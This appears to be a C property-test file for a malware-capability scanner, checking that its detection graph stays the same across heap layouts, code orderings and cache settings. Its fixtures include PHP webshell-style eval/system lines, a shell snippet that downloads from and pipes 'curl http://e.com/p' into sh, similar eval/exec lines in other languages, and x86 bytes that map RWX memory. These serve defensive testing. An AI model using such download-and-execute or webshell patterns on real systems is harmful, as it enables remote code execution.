/*
 * genome / diag_properties - the PROPERTIES of the diagnose scan, asked of the stage as a whole and not of one defect: what a scan must
 * satisfy whatever program it reads.
 *
 *   P1 DETERMINISM   one input scanned again, and again under a different heap (a pad of random blocks held across the scan, so that every
 *                    address the scan sees differs, and with them the SEEDED hash of the text route's tables, G1) gives one graph: the nodes, the
 *                    places, the inputs, the status. Binary seeds (ELF, ET_REL, PE) and one text per language.
 *   P2 ORDER         a program is a set of functions (a script, a set of statements over disjoint variables) and the graph is a function of the
 *                    program and not of the order they are laid out in: the multiset of nodes, each by its capability and by the capabilities,
 *                    roles and kinds of what it takes its inputs from, is the same over every permutation of four functions (24 layouts) and of
 *                    four PHP blocks (24). The class of defect W1 belongs to (a link that crosses `ret` into the next function) is exactly a
 *                    failure of this property.
 *   P3 IDEMPOTENCE   giving back the decode trace (kgenome_diag_walk_trim) and asking for the functions again answers the same table; the walk is
 *                    filled by one reader and read by the next without a second decode.
 *   P4 WORK ONCE     the counters the engine reads: a walk decodes the object once for the scan and the functions that share it
 *                    (kgenome_diag_walk_runs), the lineage stages solve a function at most once for each stage that asks (runs <= fns * stages),
 *                    and the text route's constants and names reach the callbacks once each, in order. Rows marked GBIN2 print the measured value:
 *                    the pending fix_gbin2 patch changes what the stages solve, and a bound is asserted, not the number.
 *
 *   P5 TRACE         the decode trace is a cache (the ledger evicts it, a cap refuses it): one object scanned with the walk's trace and with the
 *                    trace refused gives one graph and one status. D1B-N1 (2026-12-01): with the trace the wrapper pass read only the trace
 *                    segment whose index was the extent's (.init of a gcc static binary) and never .text; without it, the whole extent
 *                    (corp300 017: 2 nodes with, 6 without; 10 objects Limit without). Missed before (b): P3/P4 gave the trace back and asked
 *                    again, so the next reader rebuilt it, and no seed had two runs of executable sections.
 *
 * usage: diag_properties
 */
#include "../../fuzz/diag/diag_seed.h"
#include "../../info_itab.h"
#include "../../imptab_hold.h"
#include "../../reltab_hold.h"

static uint64_t mix(uint64_t h, uint64_t v)
{
	return (h ^ v) * 0x100000001b3ull;
}

/* ---- the graph as a layout-free value ------------------------------------------------------------------------------------------ */

/* the canonical key of a node: its capability and what its inputs come from, by the capability of the origin and not by its index */
static uint64_t node_key(const struct kgenome_diag_scan *s, uint32_t i)
{
	const struct kgenome_diag_hit *h = kgenome_diag_scan_at(s, i);
	uint64_t keys[4], k = mix(0x9e3779b97f4a7c15ull, h->cap);
	unsigned q, m = 0, j;

	for (q = 0; q < h->n_in && q < 4u; q++) {
		const struct kgenome_diag_in *x = &h->in[q];
		uint16_t oc = x->from < kgenome_diag_scan_count(s) ? kgenome_diag_scan_at(s, x->from)->cap : (uint16_t)(0xf000u + x->from);

		keys[m++] = mix(mix(mix(oc, x->role), x->how), x->kind);
	}
	for (q = 1; q < m; q++)                                  /* the inputs are a set */
		for (j = q; j > 0 && keys[j - 1u] > keys[j]; j--) {
			uint64_t t = keys[j];

			keys[j] = keys[j - 1u];
			keys[j - 1u] = t;
		}
	for (q = 0; q < m; q++)
		k = mix(k, keys[q]);
	return k;
}

static int u64_cmp(const void *a, const void *b)
{
	uint64_t x = *(const uint64_t *)a, y = *(const uint64_t *)b;

	return x < y ? -1 : x > y;
}

/* the multiset of node keys, as one number (sorted, then folded) and the node count */
static uint64_t bag(const struct kgenome_diag_scan *s, uint32_t *count)
{
	static uint64_t k[4096];
	uint32_t i, n = kgenome_diag_scan_count(s);
	uint64_t h = 0xcbf29ce484222325ull;

	if (n > 4096u)
		n = 4096u;
	for (i = 0; i < n; i++)
		k[i] = node_key(s, i);
	qsort(k, n, sizeof k[0], u64_cmp);
	for (i = 0; i < n; i++)
		h = mix(h, k[i]);
	*count = n;
	return mix(h, (uint64_t)kgenome_diag_scan_status(s));
}

/* ---- P1 ------------------------------------------------------------------------------------------------------------------------- */

static void *pad[64];

static void pad_heap(unsigned seed)
{
	unsigned i;

	for (i = 0; i < 64u; i++) {
		seed = seed * 1103515245u + 12345u;
		pad[i] = malloc(1u + (seed >> 8) % 60000u);
	}
}

static void unpad(void)
{
	unsigned i;

	for (i = 0; i < 64u; i++) {
		free(pad[i]);
		pad[i] = NULL;
	}
}

static uint64_t nodes_seen;

static uint64_t bin_sig(const uint8_t *img, size_t n, int pe, int et_rel)
{
	static struct kgenome_elf_info ei;
	itab_elf(&ei);
	static struct kgenome_pe_info pi;
	itab_pe(&pi);
	struct kgenome_obj o;
	struct kgenome_diag_scan *s;
	struct kgenome_diag_inputs in;
	struct kgenome_budget bud;
	uint64_t h;

	(void)et_rel;
	memset(&o, 0, sizeof o);
	memset(&ei, 0, sizeof ei); itab_elf(&ei);
	memset(&pi, 0, sizeof pi); itab_pe(&pi);
	if (pe ? !kgenome_pe_image_parse(kof_buf_make(img, n), itab_pe(&pi), &o) : !kgenome_elf_image_parse(kof_buf_make(img, n), itab_elf(&ei), &o))
		return 2;
	o.file_header = pe ? (const void *)&pi : (const void *)&ei;
	kgenome_budget_default(&bud, n, kgenome_diag_code_bytes(&o, n));
	bud.max_insn = bud.max_insn_resolve = 20000;
	memset(&in, 0, sizeof in);
	in.budget = &bud;
	in.lineage_stages = KGENOME_LINEAGE_S_ALL;
	in.imports = imptab_hold(&o, img, n);   /* the PE's one import table, as the engine hands it (PIPE-2) */
	in.relocs = reltab_hold(&o, img, n);    /* the ELF's one CODE relocation table, as the engine hands it (PIPE-6) */
	s = kgenome_diag_scan_with_inputs(&o, img, n, KGENOME_DIAG_RUN_ALL, &in);
	if (!s)
		return 3;
	{
		uint32_t cnt, no = kgenome_diag_oblig_count(s), i;

		h = mix(bag(s, &cnt), ds_graph_sig(s) + 1u);       /* the empty graph is a graph: its bag and its signature are equal, and a plain xor of them is zero */
		nodes_seen += cnt;
		h = mix(h, no);
		for (i = 0; i < no; i++)
			h = mix(h, kgenome_diag_oblig_at(s, i)->why);
	}
	kgenome_diag_scan_free(s);
	return h;
}

static uint64_t text_sig(uint32_t lang, const char *src)
{
	struct kgenome_diag_text_work w;
	struct kgenome_diag_text_req rq;
	struct kgenome_diag_scan *s;
	uint64_t h;
	uint32_t cnt;

	memset(&w, 0, sizeof w);
	memset(&rq, 0, sizeof rq);
	rq.base = (const uint8_t *)src;
	rq.size = strlen(src);
	rq.lang = lang;
	rq.work = &w;
	s = kgenome_diag_scan_text(&rq);
	if (!s)
		return 1;
	h = mix(mix(bag(s, &cnt), ds_graph_sig(s) + 1u), kgenome_diag_scan_eval_cut(s));
	nodes_seen += cnt;
	kgenome_diag_scan_free(s);
	return mix(h, w.edges);                                  /* not probes: they follow the seeded hash */
}

static void p1(void)
{
	uint64_t before;

	static uint8_t img[0x2000];
	static struct ds_code code;
	static struct hk_pe pe;
	unsigned i, r;
	uint64_t want;
	static const struct { uint32_t lang; const char *text; } T[] = {
		{ KGENOME_TEXTUAL_LANG_PHP, "<?php function x($t){ return gzuncompress(base64_decode($t)); }\n$f=str_replace('k','','ckrekatek_fuknkkction'); $s=$f('',$_POST[0]); $s();\neval(x($_POST[1]));\n$a1='system'; $a2=$a1; $a2($_GET[3]);\n" },
		{ KGENOME_TEXTUAL_LANG_SH, "#!/bin/sh\nx=/tmp/a\nwget -O $x http://e.com/x\nchmod +x $x\nsh $x\ncurl http://e.com/p | sh\n" },
		{ KGENOME_TEXTUAL_LANG_JS, "var a = atob(s); var f = 'ev' + 'al'; window[f](a); function h(p) { return p; } eval(h(a));\n" },
		{ KGENOME_TEXTUAL_LANG_PY, "import os, base64\nd = base64.b64decode(s)\ndef run(cmd):\n    os.system(cmd)\nrun(d)\nexec(d)\n" },
		{ KGENOME_TEXTUAL_LANG_VBS, "a = Request(\"x\")\r\nFunction f(b)\r\nDim c, d\r\nc = b\r\nCreateObject(\"WScript.Shell\").Run c\r\nf = c\r\nEnd Function\r\nExecute f(a)\r\n" },
		{ KGENOME_TEXTUAL_LANG_PERL, "my $c = $ENV{'C'};\nsystem($c);\neval($c);\n" },
	};

	for (i = 0; i < DS_NPROG; i++) {
		size_t n;

		ds_prog(&code, i);
		n = ds_elf64(img, &code, 0x3e);
		want = bin_sig(img, n, 0, 0);
		CK(want > 3u);
		for (r = 0; r < 24u; r++) {
			uint64_t got;

			pad_heap(r * 7919u + i);
			got = bin_sig(img, n, 0, 0);
			unpad();
			if (got != want) {
				printf("  FAIL P1 elf64 prog %u run %u: the graph changed with the heap\n", i, r);
				hk_fails++;
				break;
			}
		}
	}
	for (i = 0; i < DS_NKO; i++) {
		size_t n = ds_ko(img, i);

		want = bin_sig(img, n, 0, 1);
		CK(want > 3u);
		for (r = 0; r < 16u; r++) {
			uint64_t got;

			pad_heap(r * 31u + i);
			got = bin_sig(img, n, 0, 1);
			unpad();
			CK(got == want);
		}
	}
	for (i = 0; i < 8u; i++) {
		ds_pe(&pe, i);
		want = bin_sig(pe.b, pe.n, 1, 0);
		CK(want > 3u);
		for (r = 0; r < 12u; r++) {
			uint64_t got;

			pad_heap(r * 101u + i);
			got = bin_sig(pe.b, pe.n, 1, 0);
			unpad();
			CK(got == want);
		}
	}
	for (i = 0; i < sizeof T / sizeof T[0]; i++) {
		before = nodes_seen;
		want = text_sig(T[i].lang, T[i].text);
		CK(want > 3u);
		CK(nodes_seen > before);                          /* the control of the row: the text has nodes, so equal means something */
		for (r = 0; r < 64u; r++) {
			uint64_t got;

			pad_heap(r * 2654435761u + i);
			got = text_sig(T[i].lang, T[i].text);
			unpad();
			if (got != want) {
				printf("  FAIL P1 text lang %u run %u: the graph changed with the heap (the seed of the hash)\n", T[i].lang, r);
				hk_fails++;
				break;
			}
		}
	}
}

/* ---- P2 ------------------------------------------------------------------------------------------------------------------------- */

/* four independent functions, each ending in ret; the entry calls each of them (2026-11-30: D3) */
static void fn_body(struct ds_code *c, unsigned which)
{
	switch (which) {
	case 0: ds_sock(c); ds_mov_rdi_rax(c); ds_write_sys(c); break;                          /* socket then write of it */
	case 1: ds_sock(c); DS_E(c, 0xb8, 3, 0, 0, 0, 0x0f, 0x05); break;                       /* socket, then close(rdi): the descriptor is still in rdi */
	case 2: DS_E(c, 0xb8, 9, 0, 0, 0, 0x31, 0xff, 0xbe, 0, 0x10, 0, 0, 0xba, 7, 0, 0, 0, 0x0f, 0x05, 0xff, 0xd0); break;   /* mmap RWX, call it */
	default: DS_E(c, 0xb8, 1, 0, 0, 0, 0x0f, 0x05); break;                                  /* a write with nothing before it */
	}
	ds_ret(c);
}

/* the idx-th permutation of 0..3 (the factorial number system) */
static void permute(unsigned idx, unsigned *p)
{
	unsigned avail[4] = { 0, 1, 2, 3 }, left = 4, i, f = 6;

	for (i = 0; i < 4u; i++) {
		unsigned q = idx / f, j;

		idx %= f;
		p[i] = avail[q];
		for (j = q; j + 1u < left; j++)
			avail[j] = avail[j + 1u];
		left--;
		if (left > 1u)
			f /= left;
	}
}

static const char *const BLK[4] = {
	"$a1 = $_GET[0]; system($a1);\n",
	"$b1 = $_POST[0]; eval($b1);\n",
	"$c1 = base64_decode($_GET[1]); exec($c1);\n",
	"$d1 = 'sys' . 'tem'; $d1($_GET[2]);\n",
};

static void p2(void)
{
	static uint8_t img[0x2000];
	static struct ds_code code;
	uint64_t want_bin = 0, want_txt = 0;
	uint32_t want_bin_n = 0, want_txt_n = 0;
	unsigned idx;

	for (idx = 0; idx < 24u; idx++) {
		unsigned p[4], k;
		size_t n;
		struct kgenome_elf_info ei;
		itab_elf(&ei);
		struct kgenome_obj o;
		struct kgenome_diag_scan *s;
		uint32_t cnt;
		uint64_t b;
		char txt[512];
		struct kgenome_diag_text_req rq;

		permute(idx, p);
		code.n = 0;
		/* FLIP 2026-11-30 (owner D3: code no path reaches is not decoded by any reader): the entry calls the four functions, in the order of the
		 * functions (0 1 2 3) whatever the layout, then exits - four functions laid out with nothing calling three of them were one function and
		 * three unreached bodies, so the layout changed what was code. The property is the same: the graph does not follow the layout. */
		{
			unsigned at[4], call0, m;

			call0 = code.n;
			for (k = 0; k < 4u; k++)
				ds_call_to(&code, 0);           /* patched below */
			ds_exit_sys(&code);
			ds_pad(&code, 16);
			for (k = 0; k < 4u; k++) {
				at[p[k]] = code.n;
				fn_body(&code, p[k]);
				ds_pad(&code, 16);
			}
			for (m = 0; m < 4u; m++)
				ds_p32(code.b, call0 + 5u * m + 1u, (uint32_t)(at[m] - (call0 + 5u * m + 5u)));
		}
		n = ds_elf64(img, &code, 0x3e);
		memset(&o, 0, sizeof o);
		memset(&ei, 0, sizeof ei); itab_elf(&ei);
		CK(kgenome_elf_image_parse(kof_buf_make(img, n), itab_elf(&ei), &o));
		o.file_header = &ei;
		s = kgenome_diag_scan_with_inputs(&o, img, n, KGENOME_DIAG_RUN_SYSCALL,
						  &(const struct kgenome_diag_inputs){ .relocs = reltab_hold(&o, img, n) });   /* PIPE-6 */
		CK(s != NULL);
		if (s) {
			b = bag(s, &cnt);
			if (!idx) {
				want_bin = b;
				want_bin_n = cnt;
				CK(cnt >= 4u);                    /* the control: every function made its node */
			} else if (b != want_bin || cnt != want_bin_n) {
				printf("  FAIL P2 binary: layout %u (functions %u %u %u %u) is another graph (%u nodes against %u)\n", idx, p[0], p[1], p[2], p[3], cnt, want_bin_n);
				hk_fails++;
			}
			kgenome_diag_scan_free(s);
		}
		snprintf(txt, sizeof txt, "<?php\n%s%s%s%s", BLK[p[0]], BLK[p[1]], BLK[p[2]], BLK[p[3]]);
		memset(&rq, 0, sizeof rq);
		rq.base = (const uint8_t *)txt;
		rq.size = strlen(txt);
		rq.lang = KGENOME_TEXTUAL_LANG_PHP;
		s = kgenome_diag_scan_text(&rq);
		CK(s != NULL);
		if (s) {
			b = bag(s, &cnt);
			if (!idx) {
				want_txt = b;
				want_txt_n = cnt;
				CK(cnt >= 4u);
			} else if (b != want_txt || cnt != want_txt_n) {
				printf("  FAIL P2 text: block order %u %u %u %u is another graph (%u nodes against %u)\n", p[0], p[1], p[2], p[3], cnt, want_txt_n);
				hk_fails++;
			}
			kgenome_diag_scan_free(s);
		}
	}
}

/* ---- P3 and P4 ------------------------------------------------------------------------------------------------------------------ */

static int funcs_same(const struct kgenome_func_set *a, const struct kgenome_func_set *b)
{
	uint32_t i;

	if (a->n != b->n)
		return 0;
	for (i = 0; i < a->n; i++)
		if (a->v[i].off != b->v[i].off || a->v[i].len != b->v[i].len)
			return 0;
	return 1;
}

static void p3_p4(void)
{
	static uint8_t img[0x2000];
	static struct ds_code code;
	unsigned i;
	double worst = 0;

	for (i = 0; i < DS_NPROG; i++) {
		struct kgenome_elf_info ei;
		itab_elf(&ei);
		struct kgenome_obj o;
		size_t n;
		struct kgenome_diag_walk *wk = kgenome_diag_walk_new();
		struct kgenome_func_set f1, f2;
		struct kgenome_diag_inputs in;
		struct kgenome_diag_scan *s;
		struct kgenome_diag_lineage_stats ls;
		uint32_t runs_after_funcs;

		CK(wk != NULL);
		ds_prog(&code, i);
		n = ds_elf64(img, &code, 0x3e);
		memset(&o, 0, sizeof o);
		memset(&ei, 0, sizeof ei); itab_elf(&ei);
		CK(kgenome_elf_image_parse(kof_buf_make(img, n), itab_elf(&ei), &o));
		o.file_header = &ei;
		memset(&f1, 0, sizeof f1);
		memset(&f2, 0, sizeof f2);
		/* P3: the functions, the trace given back, the functions again */
		kgenome_diag_funcs_with_walk(&o, img, n, wk, &f1);
		runs_after_funcs = kgenome_diag_walk_runs(wk);
		kgenome_diag_walk_trim(wk);
		kgenome_diag_funcs_with_walk(&o, img, n, wk, &f2);
		CK(funcs_same(&f1, &f2));
		/* P4: the scan that shares the walk reads the same decode */
		memset(&in, 0, sizeof in);
		in.walk = wk;
		in.lineage_stages = KGENOME_LINEAGE_S_ALL;
		in.relocs = reltab_hold(&o, img, n);    /* the ELF's one CODE relocation table (PIPE-6) */
		s = kgenome_diag_scan_with_inputs(&o, img, n, KGENOME_DIAG_RUN_SYSCALL | KGENOME_DIAG_RUN_SYMBOL | KGENOME_DIAG_RUN_LINEAGE, &in);
		CK(s != NULL);
		if (s) {
			memset(&ls, 0, sizeof ls);
			if (kgenome_diag_lineage_stats_of(s, &ls)) {
				double ratio = ls.fns ? (double)ls.runs / (double)ls.fns : 1.0;

				CK(ls.runs >= ls.fns);
				CK(ls.runs <= 4u * ls.fns + 4u);          /* a function is solved once for each stage that asks for it again */
				if (ratio > worst)
					worst = ratio;
			}
			kgenome_diag_scan_free(s);
		}
		CK(runs_after_funcs <= 1u);                       /* the table's strategies decode nothing (metadata only); phase 2's derivation asks the walk once when the object has undeclared code with a declared start in it: the decode every later reader shares */
		CK(kgenome_diag_walk_runs(wk) <= 3u);             /* the decode of the object: the functions, the trace asked again, the scan: one decode each at most */
		printf("  GBIN2 prog %u: walk decoded %u time(s) after the functions, %u in all\n", i, runs_after_funcs, kgenome_diag_walk_runs(wk));
		if (f1.v)
			kgenome_funcs_free(&f1);
		if (f2.v)
			kgenome_funcs_free(&f2);
		kgenome_diag_walk_free(wk);
	}
	printf("  GBIN2 worst solves per function over the programs: %.2f\n", worst);
}

/* ---- P5 ------------------------------------------------------------------------------------------------------------------------- */

/* The graph of one scan sharing a walk; `cap` 1 refuses the trace (kgenome_diag_walk_set_cap), 0 lets the walk keep it. */
static uint64_t walk_sig(const uint8_t *img, size_t n, int cap, uint32_t *nodes, int *had_trace)
{
	static struct kgenome_elf_info ei;
	itab_elf(&ei);
	struct kgenome_obj o;
	struct kgenome_diag_scan *s;
	struct kgenome_diag_inputs in;
	struct kgenome_func_set f;
	struct kgenome_diag_walk *wk = kgenome_diag_walk_new();
	uint64_t h = 1;

	memset(&o, 0, sizeof o);
	memset(&ei, 0, sizeof ei); itab_elf(&ei);
	memset(&f, 0, sizeof f);
	if (!wk || !kgenome_elf_image_parse(kof_buf_make(img, n), itab_elf(&ei), &o)) {
		kgenome_diag_walk_free(wk);
		return 2;
	}
	o.file_header = &ei;
	if (cap)
		kgenome_diag_walk_set_cap(wk, 1);
	kgenome_diag_funcs_with_walk(&o, img, n, wk, &f);
	memset(&in, 0, sizeof in);
	in.walk = wk;
	in.lineage_stages = KGENOME_LINEAGE_S_ALL;
	in.relocs = reltab_hold(&o, img, n);    /* the ELF's one CODE relocation table (PIPE-6) */
	s = kgenome_diag_scan_with_inputs(&o, img, n, KGENOME_DIAG_RUN_ALL, &in);
	*had_trace = !kgenome_diag_walk_capped(wk);
	if (s) {
		h = mix(bag(s, nodes), ds_graph_sig(s) + 1u);
		kgenome_diag_scan_free(s);
	}
	if (f.v)
		kgenome_funcs_free(&f);
	kgenome_diag_walk_free(wk);
	return h;
}

/*
 * An ELF64 whose code is TWO runs of executable sections under one PT_LOAD: .init (the entry: a call into .text, a ret) and, after a
 * gap, .text, which calls a one-syscall wrapper three times (socket, write, exit). The walk keeps one trace segment per run; the scan's
 * extent is the executable segment, one range over both - the shape of every gcc static binary (.init, then .text).
 */
static size_t two_runs(uint8_t *b)
{
	static const char shn[] = "\0.init\0.text\0.shstrtab";
	static struct ds_code t;
	const unsigned init = 0x100u, text = 0x110u;
	unsigned w, sh, k;

	t.n = 0;
	DS_E(&t, 0xbf, 41, 0, 0, 0); ds_call_to(&t, 32u);
	DS_E(&t, 0xbf, 1, 0, 0, 0);  ds_call_to(&t, 32u);
	DS_E(&t, 0xbf, 60, 0, 0, 0); ds_call_to(&t, 32u);
	ds_ret(&t);
	ds_pad(&t, 32u - t.n);
	w = t.n;
	DS_E(&t, 0x89, 0xf8, 0x0f, 0x05, 0xc3);                                    /* W: mov eax,edi ; syscall ; ret */
	(void)w;
	memset(b, 0, 0x400);
	memcpy(b, "\177ELF\2\1\1", 7);
	b[16] = 2; b[18] = 0x3e; b[20] = 1;
	ds_p64(b, 24, 0x400000u + init);
	ds_p64(b, 32, 64);
	sh = 0x200u;
	ds_p64(b, 40, sh);
	b[52] = 64; b[54] = 56; b[56] = 1; b[58] = 64; b[60] = 4; b[62] = 3;
	ds_p32(b, 64, 1); ds_p32(b, 68, 5);
	ds_p64(b, 80, 0x400000u); ds_p64(b, 88, 0x400000u);
	ds_p64(b, 96, sh + 4u * 64u); ds_p64(b, 104, sh + 4u * 64u); ds_p64(b, 112, 0x1000u);
	b[init] = 0xe8;                                                             /* call .text ; ret */
	ds_p32(b, init + 1u, text - (init + 5u));
	b[init + 5u] = 0xc3;
	memcpy(b + text, t.b, t.n);
	memcpy(b + 0x180u, shn, sizeof shn);
	for (k = 1; k < 4u; k++) {
		uint8_t *s = b + sh + k * 64u;
		static const unsigned name[4] = { 0, 1, 7, 13 };

		ds_p32(s, 0, name[k]);
		ds_p32(s, 4, k == 3u ? 3u : 1u);                                      /* SHT_STRTAB : SHT_PROGBITS */
		if (k < 3u)
			ds_p64(s, 8, 6u);                                             /* SHF_ALLOC | SHF_EXECINSTR */
		ds_p64(s, 16, k < 3u ? 0x400000u + (k == 1u ? init : text) : 0u);
		ds_p64(s, 24, k == 1u ? init : k == 2u ? text : 0x180u);
		ds_p64(s, 32, k == 1u ? 6u : k == 2u ? t.n : sizeof shn);
		ds_p64(s, 48, k == 3u ? 1u : 16u);
	}
	return sh + 4u * 64u;
}

static void p5(void)
{
	static uint8_t img[0x2000];
	static struct ds_code code;
	unsigned i;

	for (i = 0; i <= DS_NPROG; i++) {
		uint32_t na = 0, nb = 0;
		int ta = 0, tb = 0;
		uint64_t a, b;
		size_t n;

		if (i < DS_NPROG) {
			ds_prog(&code, i);
			n = ds_elf64(img, &code, 0x3e);
		} else {
			n = two_runs(img);
		}
		a = walk_sig(img, n, 0, &na, &ta);
		b = walk_sig(img, n, 1, &nb, &tb);
		printf("  P5 prog %u: with the trace (%s) %u node(s) %016llx, without (%s) %u node(s) %016llx\n", i, ta ? "kept" : "refused", na,
		       (unsigned long long)a, tb ? "kept" : "refused", nb, (unsigned long long)b);
		CK(a == b);
	}
}

int main(int argc, char **argv)
{
	hk_args(argc, argv);
	p1();
	p2();
	p3_p4();
	p5();
	printf("diag_properties: %d failure(s)\n", hk_fails);
	return hk_fails != 0;
}
